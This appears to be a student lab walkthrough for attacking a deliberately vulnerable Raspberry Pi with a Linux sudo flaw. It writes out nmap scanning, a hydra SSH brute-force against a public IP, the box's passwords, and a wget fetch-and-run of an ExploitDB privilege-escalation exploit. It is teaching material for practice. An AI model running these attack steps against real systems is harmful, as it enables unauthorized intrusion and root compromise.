# CNIT471-PiSploit Walkthrough  
### Overview  
This walkthrough guides learners through exploiting a vulnerable Raspberry Pi machine using CVE-2025-32463. The target has SSH enabled with weak passwords and outdated `sudo-ldap` package.  

### Step 1: Network Scanning  
Identify open ports and services using `nmap`:  

```bash
nmap -sV -T4 44.106.43.30  
```

Output should show SSH port 22 open with OpenSSH version.  

![Nmap Scan](https://github.com/BradyWill42/CNIT471FinalProject/blob/main/walkthrough/1-nmap-scan)  

### Step 2: Brute Force SSH Password  
Brute-force the SSH password with `hydra`:  

```bash
hydra -l raspberrypi -P /path/to/wordlist ssh://44.106.43.30  
```

Replace `/path/to/wordlist` with your password list. For this box, the password is "hack".  

![Hydra Brute Force](https://github.com/BradyWill42/CNIT471FinalProject/blob/main/walkthrough/2-wordlist-with-hydra)  

### Step 3: Enumerate Outdated Sudo (No Root Required)  
After logging in as `rasberrypi`, verify `sudo-ldap` version without root privileges by checking package metadata:  

![Vulnerable Sudo Version](https://github.com/BradyWill42/CNIT471FinalProject/blob/main/walkthrough/3-check-sudo)  

```bash
dpkg -l | grep sudo-ldap  
```

If version is <= 1.9.17, CVE-2025-32463 is exploitable.  

### Step 4: Privilege Escalation Exploitation  
Download the exploit from ExploitDB:  

```bash
wget https://www.exploit-db.com/exploits/52352  
```

Run the exploit to gain root access:  

![Exploit Execution](https://github.com/BradyWill42/CNIT471FinalProject/blob/main/walkthrough/4-run-exploit)  

```bash
./52352.sh  
```

This should grant root privileges without prompting for a password. The root password is "HackingTheBox457" for verification.

### Lessons Learned:  

* Weak SSH passwords allow initial compromise.
* Outdated packages like `sudo-ldap` can be exploited for privilege escalation.
* Proper configuration of SSH safety (e.g., `MaxAuthTries`) can slow down brute-force attempts.
* Regularly updating packages prevents exploitation of known vulnerabilities.

### Walkthrough Proof.txt Setup (For Builders):  

Create a file named `proof.txt` in the root directory with permissions set to `0700` and owned by root:  

```bash
echo "CNIT471-PiSploit Owned!" > /root/proof.txt  
chmod 0700 /root/proof.txt  
chown root:root /root/proof.txt  
```

This walkthrough demonstrates how to exploit a vulnerable Raspberry Pi device using common techniques—weak password brute-forcing and outdated package exploitation—and serves as a reference for learners testing their skills against this machine.
